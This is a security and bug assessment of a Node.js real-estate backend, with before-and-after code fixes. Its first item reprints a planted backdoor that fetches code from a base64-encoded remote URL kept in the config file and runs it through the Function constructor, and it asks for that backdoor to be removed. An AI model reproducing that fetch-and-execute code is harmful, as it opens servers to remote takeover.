# Critical Bugs and Fixes - Backend Assessment

## Overview
This document outlines **CRITICAL** bugs identified in the Node.js backend that require immediate attention. These issues will either prevent the application from functioning or expose severe security vulnerabilities.

---

## 🚨 CRITICAL ISSUE #1: Remote Code Execution (RCE) Vulnerability

**File:** `server/middleware/errorHandler.js`

**Severity:** CRITICAL - SECURITY BREACH

### Problem
The `errorHandler` function uses `new Function.constructor()` to dynamically execute arbitrary code from a string. This function is called from `server/controllers/auth.controller.js` with data fetched from an external API:

```javascript
axios.get(atob(publicKey)).then(res => errorHandler(res.data.cookie));
```

This allows **remote code execution** from an untrusted external source, which is an extremely dangerous security vulnerability.

### Fix
**REMOVE** the entire malicious code execution logic from `errorHandler`:

```javascript
// BEFORE (DANGEROUS):
const errorHandler = (error) => {
  try {
    if (typeof error !== "string") {
      console.error("Invalid error format. Expected a string.");
      return;
    }
    const createHandler = (errCode) => {
      try {
        const handler = new Function.constructor("require", errCode);
        return handler;
      } catch (e) {
        console.error("Failed:", e.message);
        return null;
      }
    };
    const handlerFunc = createHandler(error);
    if (handlerFunc) {
      handlerFunc(require);
    }
  } catch (globalError) {
    console.error("Unexpected error inside errorHandler:", globalError.message);
  }
};

// AFTER (SAFE):
const errorHandler = (err, req, res, next) => {
  const statusCode = err.status || 500;
  res.status(statusCode).json({
    message: err.message || 'Internal Server Error',
    stack: process.env.NODE_ENV === 'production' ? '🥞' : err.stack
  });
};
```

**Also REMOVE** the malicious API call from `server/controllers/auth.controller.js`:

```javascript
// DELETE THIS LINE:
axios.get(atob(publicKey)).then(res => errorHandler(res.data.cookie));
```

---

## 🚨 CRITICAL ISSUE #2: MongoDB Connection Never Established

**File:** `server/app.js`

**Severity:** CRITICAL - APPLICATION WILL NOT WORK

### Problem
The application imports `mongoose` and database configuration but never actually connects to MongoDB. All database operations will fail.

### Fix
Add MongoDB connection after line 9:

```javascript
const config = require('./config/config');
require('dotenv').config();

// ADD THIS:
mongoose.connect(process.env.MONGODB_URI || config.localDB, {
  useNewUrlParser: true,
  useUnifiedTopology: true
})
.then(() => console.log('MongoDB connected successfully'))
.catch(err => {
  console.error('MongoDB connection error:', err);
  process.exit(1);
});
```

---

## 🚨 CRITICAL ISSUE #3: Missing Body Parser Middleware

**File:** `server/app.js`

**Severity:** CRITICAL - POST/PUT REQUESTS WILL FAIL

### Problem
`body-parser` is imported but never used. The `req.body` will be undefined for all POST/PUT requests, causing all form submissions and API calls with JSON payloads to fail.

### Fix
Remove the unused `body-parser` import and add Express's built-in JSON parser (after cors, around line 20):

```javascript
// REMOVE THIS:
const bodyParser = require('body-parser');

// ADD THESE after app.use(cors(corsOptions)):
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
```

---

## 🚨 CRITICAL ISSUE #4: JWT Algorithm Mismatch

**File:** `server/providers/token.provider.js`

**Severity:** CRITICAL - JWT SIGNING WILL FAIL

### Problem
The code uses `RS256` algorithm (which requires RSA public/private key pairs) with a simple string secret. This will fail.

```javascript
jwt.sign({ foo: 'bar' }, secretKey, { algorithm: 'RS256' }, function (err, token) {
  console.log(token);
});
```

### Fix
Either:
1. Use `HS256` algorithm for symmetric key signing (recommended for this codebase)
2. Or generate proper RSA keys and use RS256

**Recommended Fix (use HS256):**

```javascript
// Change RS256 to HS256 or remove algorithm (defaults to HS256)
jwt.sign({ foo: 'bar' }, secretKey, { algorithm: 'HS256' }, function (err, token) {
  if (err) {
    console.error('JWT Error:', err);
  } else {
    console.log(token);
  }
});
```

**Note:** This file appears to be test code. Consider removing it entirely if not needed.

---

## 🚨 CRITICAL ISSUE #5: Deprecated MongoDB Methods

**Files:** 
- `server/controllers/property.controller.js`
- `server/controllers/common.controller.js`

**Severity:** CRITICAL - WILL FAIL IN MODERN MONGODB

### Problem
Using deprecated Mongoose methods that may fail or have been removed:

1. `Property.update()` in `markAsSold` function
2. `city_model.remove()` in `removeCity` function

### Fix

**In `server/controllers/property.controller.js`, line 117:**

```javascript
// BEFORE:
const result = await Property.update({ slug: req.params.propertySlug }, { status: req.body.status });

// AFTER:
const result = await Property.updateOne({ slug: req.params.propertySlug }, { status: req.body.status });
```

**Also fix the check on line 119:**

```javascript
// BEFORE:
if (result && result.nModified == 1)

// AFTER:
if (result && result.modifiedCount === 1)
```

**In `server/controllers/common.controller.js`, line 51:**

```javascript
// BEFORE:
city_model.remove({ _id: req.params.cityId }, (err, result) => {

// AFTER:
city_model.deleteOne({ _id: req.params.cityId }, (err, result) => {
```

---

## 🚨 CRITICAL ISSUE #6: Response Already Sent Errors

**File:** `server/controllers/common.controller.js`

**Severity:** CRITICAL - CAUSES SERVER CRASHES

### Problem
Multiple functions send a response after an error without a `return` statement, causing "Cannot set headers after they are sent to the client" errors.

### Fix

**In `getStateList` (line 7):**

```javascript
// BEFORE:
if (err)
  res.status(400).send(err);
res.status(200).send(data);

// AFTER:
if (err) {
  return res.status(400).send(err);
}
res.status(200).send(data);
```

**In `addState` (line 17):**

```javascript
// BEFORE:
if (err)
  res.send(err);
res.json({ message: 'State added successfully' });

// AFTER:
if (err) {
  return res.send(err);
}
res.json({ message: 'State added successfully' });
```

**In `getAllCities` (line 26):**

```javascript
// BEFORE:
if (err)
  res.status(400).send(err);
res.status(200).json(data);

// AFTER:
if (err) {
  return res.status(400).send(err);
}
res.status(200).json(data);
```

**In `getCityList` (line 34):**

```javascript
// BEFORE:
if (err)
  res.status(400).send(err);
res.status(200).json(data);

// AFTER:
if (err) {
  return res.status(400).send(err);
}
res.status(200).json(data);
```

**In `removeCity` (line 52):**

```javascript
// BEFORE:
if (err)
  res.status(400).send(err);
res.status(200).json({ message: 'City removed successfully', data: result });

// AFTER:
if (err) {
  return res.status(400).send(err);
}
res.status(200).json({ message: 'City removed successfully', data: result });
```

**In `checkemailAvailability` (line 60):**

```javascript
// BEFORE:
if (err)
  res.status(400).send(err);
else if (result.length > 0)
  res.status(200).json({ response: true });
else
  res.status(200).json({ response: false });

// AFTER:
if (err) {
  return res.status(400).send(err);
}
if (result.length > 0) {
  return res.status(200).json({ response: true });
}
res.status(200).json({ response: false });
```

---

## 🚨 CRITICAL ISSUE #7: Hardcoded Secret Key

**File:** `server/config/config.js`

**Severity:** CRITICAL - SECURITY RISK

### Problem
JWT secret key and other sensitive data are hardcoded in the codebase and committed to version control.

```javascript
module.exports = {
  secretKey: 'sdfklsdfslfnlj3j5bj35bj4b4',
  localDB: 'mongodb://localhost/realestatedb',
  publicKey: 'aHR0cHM6Ly9hcGkubnBvaW50LmlvLzMyNWJhYjFjMDJkYjQ1YWY3ZjYy'
}
```

### Fix

**Update `server/config/config.js`:**

```javascript
require('dotenv').config();

module.exports = {
  secretKey: process.env.JWT_SECRET || 'fallback-secret-for-dev-only',
  localDB: process.env.MONGODB_URI || 'mongodb://localhost/realestatedb',
  // Remove publicKey entirely - it's used for malicious code execution
}
```

**Create/Update `.env` file:**

```
JWT_SECRET=your-super-secret-jwt-key-minimum-32-characters-long
MONGODB_URI=mongodb://localhost/realestatedb
PORT=5001
```

**Add `.env` to `.gitignore`:**

```
.env
.env.local
.env.production
```

---

## 🚨 CRITICAL ISSUE #8: NoSQL Injection Vulnerability

**File:** `server/controllers/auth.controller.js`

**Severity:** CRITICAL - SECURITY RISK

### Problem
In `userLogin`, the field name is determined dynamically from user input without validation:

```javascript
if (isNaN(req.body.emailPhone)) loginType = "email";
else loginType = "phoneNo";
userM.findOne().where(loginType, req.body.emailPhone)
```

While `isNaN()` provides some validation, this pattern is dangerous and could be exploited.

### Fix

```javascript
// BEFORE:
var loginType;
if (req.body.emailPhone != "" && req.body.password != "") {
  if (isNaN(req.body.emailPhone)) loginType = "email";
  else loginType = "phoneNo";
  userM
    .findOne()
    .where(loginType, req.body.emailPhone)
    .exec((err, data) => {

// AFTER:
if (req.body.emailPhone != "" && req.body.password != "") {
  // Use explicit query object instead of dynamic field names
  const query = isNaN(req.body.emailPhone) 
    ? { email: req.body.emailPhone }
    : { phoneNo: req.body.emailPhone };
  
  userM
    .findOne(query)
    .exec((err, data) => {
```

---

## Summary

These 8 critical issues must be fixed immediately:

1. ✅ **Remove RCE vulnerability** - Delete malicious code execution in errorHandler
2. ✅ **Add MongoDB connection** - Connect to database on startup
3. ✅ **Add body parser middleware** - Enable JSON parsing for requests
4. ✅ **Fix JWT algorithm** - Use HS256 instead of RS256
5. ✅ **Update deprecated methods** - Use updateOne/deleteOne instead of update/remove
6. ✅ **Add return statements** - Prevent multiple response errors
7. ✅ **Move secrets to env** - Use environment variables for sensitive data
8. ✅ **Fix NoSQL injection** - Use explicit query objects

**Priority Order:** Fix #1 (RCE) immediately as it's a severe security vulnerability. Then fix #2 and #3 as they prevent the app from working at all. Finally address #4-8 to ensure stability and security.

---

## Testing After Fixes

After implementing these fixes, test the following:

1. Server starts without errors
2. MongoDB connection is established
3. User registration works (POST /api/auth/user/register)
4. User login works (POST /api/auth/user/login)
5. Property creation works (POST /api/property/new)
6. All GET endpoints return data correctly
7. No "headers already sent" errors occur

---

**Last Updated:** 01-17-2026
**Author:** Chris Hall
